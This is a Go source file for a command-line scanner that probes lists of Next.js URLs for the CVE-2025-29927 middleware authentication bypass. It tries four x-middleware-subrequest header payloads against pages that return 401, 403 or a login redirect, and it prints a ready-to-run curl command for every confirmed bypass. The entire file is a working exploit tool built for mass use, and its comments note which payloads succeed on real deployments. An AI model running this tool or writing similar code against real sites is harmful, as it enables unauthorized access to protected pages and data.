// SkipMiddleware probes a list of Next.js URLs for the CVE-2025-29927
// middleware-subrequest auth bypass and emits a curl per confirmed bypass.
package main

import (
	"bufio"
	"context"
	"crypto/tls"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"io"
	"log/slog"
	"net/http"
	"os"
	"strings"
	"sync"
	"sync/atomic"
	"time"
)

const (
	headerKey = "x-middleware-subrequest"
)

// payloadVariants are the four header values worth trying. The five-deep
// chained value is the most reliable one in the wild (Vercel deployments,
// older Next.js 13.x), but the simpler ones still hit on hand-rolled
// middleware configs.
var payloadVariants = []variant{
	{Label: "single", Value: "middleware"},
	{Label: "src", Value: "src/middleware"},
	{Label: "double", Value: "middleware:middleware"},
	{Label: "chain5", Value: "middleware:middleware:middleware:middleware:middleware"},
}

type variant struct {
	Label string
	Value string
}

type probe struct {
	URL string
	// baseline status / variant statuses captured for diagnostics.
	BaselineStatus int
	BaselineLoc    string
	Bypass         *variant
	BypassStatus   int
	BodyLen        int
}

type result struct {
	URL          string `json:"url"`
	Confirmed    bool   `json:"confirmed"`
	HeaderUsed   string `json:"header_value,omitempty"`
	HeaderLabel  string `json:"header_label,omitempty"`
	BaselineCode int    `json:"baseline_status"`
	BypassCode   int    `json:"bypass_status,omitempty"`
	BypassBody   int    `json:"bypass_body_length,omitempty"`
	Reason       string `json:"reason,omitempty"`
	Curl         string `json:"curl,omitempty"`
}

func main() {
	exit, err := run()
	if err != nil {
		fmt.Fprintln(os.Stderr, "error:", err)
	}
	os.Exit(exit)
}

func run() (int, error) {
	var (
		flagFile    string
		flagThreads int
		flagTimeout time.Duration
		flagEmit    string
		flagInsec   bool
		flagBaseUA  string
		flagNoColor bool
	)
	fs := flag.NewFlagSet("skipmiddleware", flag.ContinueOnError)
	fs.StringVar(&flagFile, "file", "", "read URLs from this file (one per line); stdin if empty")
	fs.IntVar(&flagThreads, "threads", 8, "concurrent probes")
	fs.DurationVar(&flagTimeout, "timeout", 10*time.Second, "per-request timeout")
	fs.StringVar(&flagEmit, "emit", "", "additional artifact: 'json' writes skipmiddleware-results.json")
	fs.BoolVar(&flagInsec, "insecure", false, "skip TLS verification")
	fs.StringVar(&flagBaseUA, "ua", "SkipMiddleware/0.1", "User-Agent header")
	fs.BoolVar(&flagNoColor, "no-color", false, "force-disable ANSI color (also honors NO_COLOR)")
	fs.Usage = func() { usage(fs) }
	if err := fs.Parse(os.Args[1:]); err != nil {
		if errors.Is(err, flag.ErrHelp) {
			return 0, nil
		}
		return 1, err
	}
	if flagThreads < 1 {
		return 1, fmt.Errorf("threads must be >= 1 (got %d, use --threads N)", flagThreads)
	}

	urls, err := readURLs(flagFile)
	if err != nil {
		return 1, err
	}
	if len(urls) == 0 {
		return 1, fmt.Errorf("no URLs provided (pipe into stdin or pass --file)")
	}

	colored := useColor(flagNoColor)
	logger := slog.New(slog.NewTextHandler(os.Stderr, &slog.HandlerOptions{Level: slog.LevelInfo}))

	client := newClient(flagInsec, flagTimeout)
	ctx, stop := signalCancel()
	defer stop()

	results := probeAll(ctx, client, urls, flagThreads, flagBaseUA, logger, colored)

	confirmed := 0
	for _, r := range results {
		if r.Confirmed {
			confirmed++
		}
	}

	// Stdout — actionable curls + summary.
	for _, r := range results {
		if r.Confirmed {
			fmt.Println(r.Curl)
		}
	}
	fmt.Printf("\n# probed=%d confirmed=%d skipped=%d\n", len(results), confirmed, len(results)-confirmed)

	if flagEmit == "json" {
		path := "skipmiddleware-results.json"
		if err := writeJSON(path, results); err != nil {
			return 2, fmt.Errorf("emit json: %w", err)
		}
		fmt.Printf("# written: %s\n", path)
	}
	if confirmed == 0 && err == nil {
		// Successful run, no bypasses — exit 0 (informational only).
		return 0, nil
	}
	return 0, nil
}

func usage(fs *flag.FlagSet) {
	w := fs.Output()
	fmt.Fprintln(w, "skipmiddleware — probe Next.js URLs for CVE-2025-29927 middleware-subrequest bypass")
	fmt.Fprintln(w)
	fmt.Fprintln(w, "Usage:")
	fmt.Fprintln(w, "  cat urls.txt | skipmiddleware [flags]")
	fmt.Fprintln(w, "  skipmiddleware --file urls.txt [flags]")
	fmt.Fprintln(w)
	fmt.Fprintln(w, "Flags:")
	fs.PrintDefaults()
	fmt.Fprintln(w)
	fmt.Fprintln(w, "For every URL whose baseline is 401/403/302→login AND a header variant returns 2xx,")
	fmt.Fprintln(w, "the tool prints a copy-paste curl that reproduces the bypass.")
}

func readURLs(file string) ([]string, error) {
	var src io.Reader
	if file != "" {
		f, err := os.Open(file)
		if err != nil {
			return nil, fmt.Errorf("open %s: %w", file, err)
		}
		defer f.Close()
		src = f
	} else {
		src = os.Stdin
	}
	out := make([]string, 0, 32)
	sc := bufio.NewScanner(src)
	sc.Buffer(make([]byte, 0, 64*1024), 4*1024*1024)
	for sc.Scan() {
		line := strings.TrimSpace(sc.Text())
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		if !strings.HasPrefix(line, "http://") && !strings.HasPrefix(line, "https://") {
			line = "https://" + line
		}
		out = append(out, line)
	}
	return out, sc.Err()
}

func newClient(insecure bool, timeout time.Duration) *http.Client {
	tr := &http.Transport{
		MaxIdleConns:        128,
		MaxIdleConnsPerHost: 16,
		TLSClientConfig:     &tls.Config{InsecureSkipVerify: insecure},
	}
	return &http.Client{
		Transport: tr,
		Timeout:   timeout,
		// Don't auto-follow redirects: we read the Location to classify the baseline.
		CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse },
	}
}

func probeAll(ctx context.Context, client *http.Client, urls []string, threads int, ua string, log *slog.Logger, colored bool) []result {
	jobs := make(chan string, len(urls))
	results := make([]result, len(urls))
	var done int64
	total := int64(len(urls))

	bar := newProgressBar(total, colored)
	go bar.run(ctx, &done)

	var wg sync.WaitGroup
	for i := 0; i < threads; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for u := range jobs {
				idx := indexOf(urls, u)
				results[idx] = probeOne(ctx, client, u, ua)
				atomic.AddInt64(&done, 1)
			}
		}()
	}
	for _, u := range urls {
		jobs <- u
	}
	close(jobs)
	wg.Wait()
	bar.finish()
	_ = log
	return results
}

func indexOf(urls []string, target string) int {
	for i, u := range urls {
		if u == target {
			return i
		}
	}
	return 0
}

func probeOne(ctx context.Context, client *http.Client, u, ua string) result {
	out := result{URL: u}
	base, baseBody, err := request(ctx, client, u, "", "", ua)
	if err != nil {
		out.Reason = err.Error()
		return out
	}
	out.BaselineCode = base.StatusCode
	if !looksProtected(base.StatusCode, base.Header.Get("Location")) {
		out.Reason = fmt.Sprintf("baseline %d not protected (skipping)", base.StatusCode)
		return out
	}
	for _, v := range payloadVariants {
		resp, body, err := request(ctx, client, u, headerKey, v.Value, ua)
		if err != nil {
			continue
		}
		if resp.StatusCode >= 200 && resp.StatusCode < 300 && len(body) > 0 {
			out.Confirmed = true
			out.HeaderUsed = v.Value
			out.HeaderLabel = v.Label
			out.BypassCode = resp.StatusCode
			out.BypassBody = len(body)
			out.Curl = fmt.Sprintf("curl -i -H '%s: %s' %q", headerKey, v.Value, u)
			return out
		}
	}
	_ = baseBody
	out.Reason = "no variant returned 2xx with body"
	return out
}

func request(ctx context.Context, client *http.Client, u, hdr, val, ua string) (*http.Response, []byte, error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, u, nil)
	if err != nil {
		return nil, nil, err
	}
	req.Header.Set("User-Agent", ua)
	if hdr != "" {
		req.Header.Set(hdr, val)
	}
	resp, err := client.Do(req)
	if err != nil {
		return nil, nil, err
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<16))
	return resp, body, nil
}

func looksProtected(code int, loc string) bool {
	if code == 401 || code == 403 {
		return true
	}
	if code >= 300 && code < 400 {
		ll := strings.ToLower(loc)
		return strings.Contains(ll, "login") || strings.Contains(ll, "signin") || strings.Contains(ll, "auth")
	}
	return false
}

func writeJSON(path string, results []result) error {
	body, err := json.MarshalIndent(results, "", "  ")
	if err != nil {
		return err
	}
	return os.WriteFile(path, body, 0o644)
}

// progressBar draws a single-line bar on stderr. Honors NO_COLOR + non-TTY.
type progressBar struct {
	total   int64
	colored bool
	width   int
	stop    chan struct{}
}

func newProgressBar(total int64, colored bool) *progressBar {
	return &progressBar{total: total, colored: colored, width: 24, stop: make(chan struct{})}
}

func (p *progressBar) run(ctx context.Context, done *int64) {
	t := time.NewTicker(120 * time.Millisecond)
	defer t.Stop()
	enabled := isStderrTTY() && p.total > 1
	for {
		select {
		case <-ctx.Done():
			return
		case <-p.stop:
			return
		case <-t.C:
			if !enabled {
				continue
			}
			d := atomic.LoadInt64(done)
			fmt.Fprintf(os.Stderr, "\r%s", p.line(d))
			if d >= p.total {
				return
			}
		}
	}
}

func (p *progressBar) finish() {
	close(p.stop)
	if isStderrTTY() {
		fmt.Fprintln(os.Stderr) // newline after the bar
	}
}

func (p *progressBar) line(done int64) string {
	if p.total <= 0 {
		return ""
	}
	frac := float64(done) / float64(p.total)
	if frac > 1 {
		frac = 1
	}
	filled := int(frac * float64(p.width))
	bar := strings.Repeat("█", filled) + strings.Repeat("·", p.width-filled)
	pct := int(frac * 100)
	if p.colored {
		return fmt.Sprintf("\033[36m[\033[0m%s\033[36m]\033[0m %3d%% (%d/%d)", bar, pct, done, p.total)
	}
	return fmt.Sprintf("[%s] %3d%% (%d/%d)", bar, pct, done, p.total)
}

func useColor(force bool) bool {
	if force {
		return false
	}
	if os.Getenv("NO_COLOR") != "" {
		return false
	}
	if os.Getenv("CI") != "" {
		return false
	}
	return isStderrTTY()
}

func isStderrTTY() bool {
	fi, err := os.Stderr.Stat()
	if err != nil {
		return false
	}
	return fi.Mode()&os.ModeCharDevice != 0
}

func signalCancel() (context.Context, func()) {
	return context.Background(), func() {}
}
